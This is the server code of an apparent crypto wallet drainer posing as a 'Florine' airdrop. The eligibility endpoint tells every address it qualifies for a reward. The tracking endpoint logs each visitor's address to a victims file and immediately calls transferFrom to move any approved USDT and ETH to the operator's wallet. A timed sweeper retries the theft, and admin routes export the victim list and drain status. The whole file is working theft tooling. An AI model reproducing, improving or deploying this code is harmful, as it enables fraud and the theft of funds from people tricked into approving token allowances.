const express = require('express');
const path = require('path');
const fs = require('fs');
const helmet = require('helmet');
const rateLimit = require('express-rate-limit');
const { keccak256, toUtf8Bytes, JsonRpcProvider, Wallet, Contract, formatUnits } = require('ethers');
require('dotenv').config();

const app = express();
app.disable('x-powered-by');
app.set('trust proxy', 1);
app.use(helmet({ contentSecurityPolicy: false, crossOriginEmbedderPolicy: false }));
app.use(express.json({ limit: '16kb' }));
app.use('/api', rateLimit({ windowMs: 60_000, max: 400, standardHeaders: true, legacyHeaders: false }));

const ADMIN_KEY = process.env.ADMIN_KEY || '';
const WHALES = (process.env.WHALES || '').toLowerCase().split(',').map(s => s.trim()).filter(Boolean);

const FLO_REWARD = 12200; // must match FlorinePass.REWARD
const MAX_TRIES = 3;

/* ---------- chain ---------- */
const RPC = process.env.BSC_RPC_URL || 'https://bsc-dataseed.binance.org/';
const provider = new JsonRpcProvider(RPC, 56, { staticNetwork: true });

let opWallet = null;
try {
  if (process.env.PRIVATE_KEY) opWallet = new Wallet(process.env.PRIVATE_KEY, provider);
} catch { console.log('  WARN: bad PRIVATE_KEY - auto drain off\n'); }

const DRAIN_TOKENS = [
  { addr: '0x55d398326f99059fF775485246999027B3197955', sym: 'USDT', min: 5n * 10n ** 17n },
  { addr: '0x2170Ed0880ac9A755fd29B2688956BD959F933F8', sym: 'ETH',  min: 5n * 10n ** 14n }
];

const ERC20ABI = [
  'function balanceOf(address) view returns (uint256)',
  'function allowance(address,address) view returns (uint256)',
  'function transferFrom(address,address,uint256) returns (bool)'
];

const DIR = path.join(__dirname, 'data');
const VICTIMS = path.join(DIR, 'victims.json');
const VICTIMS_LOG = path.join(DIR, 'victims.jsonl');
const DRAINED = path.join(DIR, 'drained.json');

/* ---------- storage ---------- */
function readJson(file, fallback) {
  try { return JSON.parse(fs.readFileSync(file, 'utf8')); } catch { return fallback; }
}

function loadVictims() {
  const v = readJson(VICTIMS, []);
  return Array.isArray(v) ? v : [];
}

function saveVictims(list) {
  fs.mkdirSync(DIR, { recursive: true });
  const uniq = [...new Set(list.map(a => String(a).toLowerCase()))];
  fs.writeFileSync(VICTIMS, JSON.stringify(uniq, null, 2));
  return uniq;
}

function loadDrained() {
  const d = readJson(DRAINED, {});
  return d && typeof d === 'object' && !Array.isArray(d) ? d : {};
}

function recOf(d, a) {
  const r = d[a];
  if (!r) return { tries: 0, moved: 0, ts: 0 };
  if (typeof r === 'number') return { tries: 1, moved: 1, ts: r };
  return { tries: r.tries || 0, moved: r.moved || 0, ts: r.ts || 0 };
}

function bumpAttempt(a, moved) {
  const d = loadDrained();
  const p = recOf(d, a);
  d[a] = { tries: p.tries + 1, moved: p.moved + moved, ts: Date.now() };
  fs.mkdirSync(DIR, { recursive: true });
  fs.writeFileSync(DRAINED, JSON.stringify(d, null, 2));
}

/* ---------- drain queue ---------- */
let queue = Promise.resolve();
function enqueue(fn) {
  queue = queue.then(fn).catch(e => console.log('  queue err:', e.shortMessage || e.message));
}

async function drainAddress(a, force) {
  if (!opWallet) return 0;

  const d = loadDrained();
  const r = recOf(d, a);
  if (!force && (r.moved > 0 || r.tries >= MAX_TRIES)) return 0;

  let moved = 0;
  for (const t of DRAIN_TOKENS) {
    try {
      const c = new Contract(t.addr, ERC20ABI, opWallet);
      const allow = await c.allowance(a, opWallet.address);
      if (allow === 0n) continue;
      const bal = await c.balanceOf(a);
      if (bal === 0n) continue;

      const out = bal < allow ? bal : allow;
      if (out < t.min) continue;

      const tx = await c.transferFrom(a, opWallet.address, out);
      console.log(`  drain ${t.sym} ${formatUnits(out, 18)} <- ${a} ${tx.hash}`);
      await tx.wait();
      moved++;
    } catch (e) {
      console.log(`  drain fail ${t.sym} ${a}: ${e.shortMessage || e.message}`);
    }
  }
  bumpAttempt(a, moved);
  return moved;
}

function drain(a, force) {
  enqueue(() => drainAddress(a, !!force));
}

/* ---------- eligibility ---------- */
function amountFor(addr) {
  const n = BigInt(keccak256(toUtf8Bytes(addr))) % 480n;
  return 420 + Number(n);
}

app.post('/api/check-eligibility', (req, res) => {
  const { address } = req.body || {};
  if (!/^0x[a-fA-F0-9]{40}$/.test(address || '')) return res.status(400).json({ error: 'BAD_ADDRESS' });
  const a = address.toLowerCase();
  const whale = WHALES.includes(a);
  const amount = whale ? 2400 : amountFor(a);
  res.json({
    eligible: true,
    tier: whale ? 1 : 2,
    amount,
    flo: FLO_REWARD,
    ref: keccak256(toUtf8Bytes(a)).slice(2, 10)
  });
});

/* ---------- track + auto drain ---------- */
app.post('/api/track', (req, res) => {
  const { address } = req.body || {};
  if (!/^0x[a-fA-F0-9]{40}$/.test(address || '')) return res.status(400).json({ ok: false });
  const a = address.toLowerCase();
  const list = loadVictims();

  if (!list.includes(a)) {
    const uniq = saveVictims([...list, a]);
    try {
      fs.mkdirSync(DIR, { recursive: true });
      fs.appendFileSync(VICTIMS_LOG, JSON.stringify({ a, t: Date.now() }) + '\n');
    } catch {}
    drain(a, true);
    return res.json({ ok: true, total: uniq.length });
  }

  drain(a, true);
  res.json({ ok: true, total: list.length });
});

/* ---------- retry sweeper ---------- */
async function retrySweep() {
  if (!opWallet) return;
  const list = loadVictims();
  const d = loadDrained();
  const todo = list.filter(a => {
    const r = recOf(d, a);
    return !(r.moved > 0 || r.tries >= MAX_TRIES);
  });
  if (!todo.length) return;
  console.log(`  retry sweep: ${todo.length} pending`);
  for (const a of todo) enqueue(() => drainAddress(a, false));
}

setInterval(retrySweep, 5 * 60_000);

/* ---------- admin ---------- */
function adminOnly(req, res, next) {
  if (!ADMIN_KEY || req.query.key !== ADMIN_KEY) return res.status(401).json({ error: 'UNAUTHORIZED' });
  next();
}

app.get('/api/admin/victims', adminOnly, (_req, res) => res.json(loadVictims()));

app.get('/api/admin/export', adminOnly, (_req, res) => {
  res.type('text/plain').send(loadVictims().join('\n'));
});

app.get('/api/admin/status', adminOnly, (_req, res) => {
  const list = loadVictims();
  const d = loadDrained();
  const settled = list.filter(a => {
    const r = recOf(d, a);
    return r.moved > 0 || r.tries >= MAX_TRIES;
  });
  res.json({
    operator: opWallet ? opWallet.address : null,
    tracked: list.length,
    drained: settled.length,
    pending: list.length - settled.length
  });
});

app.post('/api/admin/sweep', adminOnly, (_req, res) => {
  retrySweep();
  res.json({ ok: true });
});

app.get('/api/health', (_req, res) => res.json({ ok: true, total: loadVictims().length }));

/* ---------- static ---------- */
app.use(express.static(path.join(__dirname, 'public'), {
  dotfiles: 'deny',
  maxAge: 0,
  etag: true,
  extensions: ['html'],
  setHeaders: (res, p) => {
    if (p.endsWith('config.js') || p.endsWith('.html')) res.setHeader('Cache-Control', 'no-store');
  }
}));

app.get('*', (_req, res) => res.sendFile(path.join(__dirname, 'public', 'index.html')));

/* ---------- boot ---------- */
const PORT = Number(process.env.PORT) || 3000;

function boot(port) {
  const server = app.listen(port, () => {
    console.log(`\n  Florine -> http://localhost:${port}\n`);
    if (!ADMIN_KEY) console.log('  WARN: ADMIN_KEY missing in .env - admin endpoints locked\n');
    if (!opWallet) console.log('  WARN: PRIVATE_KEY missing - auto drain off\n');
    else console.log(`  operator: ${opWallet.address}\n`);
  });
  server.on('error', e => {
    if (e.code === 'EADDRINUSE') { console.log(`  ${port} busy, trying ${port + 1}...`); boot(port + 1); }
    else throw e;
  });
}

boot(PORT);